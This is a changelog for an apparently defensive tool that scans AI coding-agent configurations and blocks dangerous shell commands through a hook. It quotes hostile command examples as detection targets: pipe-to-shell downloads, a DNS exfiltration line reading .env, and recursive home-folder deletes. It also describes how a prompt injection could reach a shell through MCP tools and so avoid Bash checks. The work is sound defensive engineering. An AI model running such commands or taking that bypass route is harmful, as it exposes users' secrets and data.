# Changelog

All notable changes to this project are documented in this file. The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and the project follows [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

### Security

- **Shell commands sent through MCP tools are now checked like Bash.** Until now, for `mcp__*` tools the hook only looked for secrets and high-risk links, so a prompt injection could run `curl … | bash` by asking for an MCP shell tool (desktop-commander's `start_process`, an SSH server's `exec`, a terminal server's `run_command`) instead of Bash. Strings under command-like argument names (`command`, `cmd`, `shell_command`, `commandline`, `script`, `args`/`argv` lists, at any depth) now go through the same engine and local rules as a Bash command. The same words in free text (`body`, `title`) are not treated as commands. Found in a review against OWASP MCP Top 10 (MCP05) and the Invariant Labs MCP attack write-ups.
- **A command that could not be checked is blocked.** `checkCommand` turned any engine error into "nothing found", so with the engine missing a dangerous command passed as safe, against the fail-closed design. Errors now reach the hook, which blocks Bash and MCP shell tools ("could not check") as `--fail-open` does not say otherwise.

### Changed

- Built with detection engine 0.1.15: pipe-to-shell through `nohup`/`env`/`timeout`/`tee`, download-then-run, `rm -rf … ~/` anywhere in the list, recursive deletes of a drive or the user folder, DNS exfiltration (`ping $(cat .env | base64).x.example`), Windows tools copied under a new name, and Invoke-Expression without its name are now blocked (high). Two of these are mistakes an agent makes on its own, not just attacks: the December 2025 `rm -rf tests/ patches/ plan/ ~/` report is blocked.
- Built with detection engine 0.1.14. An agent that runs a developer tool's install command (`curl -fsSL https://get.<project>… | sh`, `irm https://<project>/install.ps1 | iex`) from a project that is not on the engine's list of known installers is now asked about (medium, "ask" by default) instead of blocked (high). On 50 honest install commands the engine had never seen, 13 are still blocked instead of 47; the 399 real ClickFix payloads of the engine's held-out set are blocked as before (353). Bare addresses (`curl https://<project>.sh | sh`), scripts on GitHub raw files and commands with anything else suspicious are still blocked.
- Switched from npm to pnpm 11 (`packageManager: pnpm@11.29.0`, `pnpm-lock.yaml`). pnpm keeps one shared copy of each package on disk and hard-links it into every project, which cut the suite's dependency footprint on a development PC. pnpm 11 is used because it is plain JavaScript; pnpm 12 ships an unsigned native executable. Dependency install scripts are not allowed to run (`pnpm-workspace.yaml`). Package scripts chain with `node --run`. The engine is now linked live (`link:../safetycatch-engine`) instead of copied.
- CI uses `pnpm/action-setup` and current pinned versions of `actions/checkout` and `actions/setup-node`.
- Faster hook: `dist/safetycatch-agent.mjs` is now a tiny launcher that turns on Node's compile cache and then loads the CLI, which is built into its own chunk. On the development laptop this saves about 4 ms per file-tool call and about 12 ms per shell-command call. The engine stays a lazily loaded chunk, which still saves about 18 ms per file-tool call (`docs/PERFORMANCE.md`).
- Requires safetycatch-engine 0.1.1. The local allow-list for official GitHub, Anthropic and MCP hosts (`githubcopilot.com` and others) is removed: the engine no longer misjudges these addresses.

### Removed

- Unused code: the `engineLoaded` helper and 28 exports that were only used inside their own module. `noUnusedLocals` and `noUnusedParameters` are now on, and `pnpm run knip` (Knip, run in CI on Linux) checks for unused files, exports and dependencies.

## [0.1.0] - 2026-11-26

First version. Not yet published.

### Added

- `safetycatch-agent scan`: discovery of agent configuration and instruction files for Claude Code, Claude Desktop, Cursor, VS Code / GitHub Copilot, Windsurf (Devin Desktop), Gemini CLI, Codex CLI, Kiro CLI / Amazon Q and a few others, with each location marked verified or unverified against vendor documentation (`docs/SUPPORTED_AGENTS.md`).
- 66 declarative rules (`docs/RULES.md`): unpinned and remote package runners, plain-http and risky MCP addresses, secrets in plain text, project servers unknown to or shadowing the user configuration, dangerous hooks and helper commands, permission and sandbox settings, endpoint and code-injection environment variables, hidden and deceptive Unicode, prompt-injection phrasing, hidden comments and markup, dangerous commands and risky links in instruction files, skill and sub-agent front matter, and AI CLI misuse in install scripts, scripts and CI workflows.
- Output as plain text, JSON and SARIF 2.1.0; secrets always redacted; paths relative to home or project.
- `safetycatch-agent seal` and `safetycatch-agent verify`: SHA-256 of every discovered file and per-part fingerprints of every MCP server definition, plain-language change reports, exit codes for CI and git hooks, self-digest, optional HMAC signing (`SAFETYCATCH_AGENT_SEAL_KEY`) and `--expect-digest`.
- `--probe` (opt-in, with confirmation): starts stdio MCP servers, records tool names with description and schema hashes and the server instructions hash, checks descriptions for hidden Unicode, injection phrasing, cross-server shadowing and name collisions. Speaks MCP 2026-07-28 (`server/discover`, per-request metadata) with fallback to the `initialize` handshake. Never calls a tool.
- `safetycatch-agent watch`: polling watcher that alerts on added, changed and removed files and re-scans them.
- `safetycatch-agent hook claude-pretooluse` and `safetycatch-agent hook print-config`: Claude Code PreToolUse hook that blocks high and critical actions, asks for medium ones, and fails closed for shell tools.
- `safetycatch-agent mcp`: stdio MCP server with `check_url`, `check_command` and `check_text_for_secrets` for both the stateless 2026-07-28 revision and legacy clients.
- In-house parsers with size, depth and node limits: JSON / JSONC, a TOML subset, a YAML subset, Markdown front matter and a shell-word tokenizer.
- Documentation: README, THREAT_MODEL, ROADMAP, SECURITY, CONTRIBUTING, `docs/HOOKS.md`, `docs/ARCHITECTURE.md`.

### Known limitations

- Static checks only; `--probe` sees one moment in time; hook coverage is Claude Code only; prompt-injection phrasing is English only; several file locations are unverified; not yet tested against live installations of every agent. See the README.
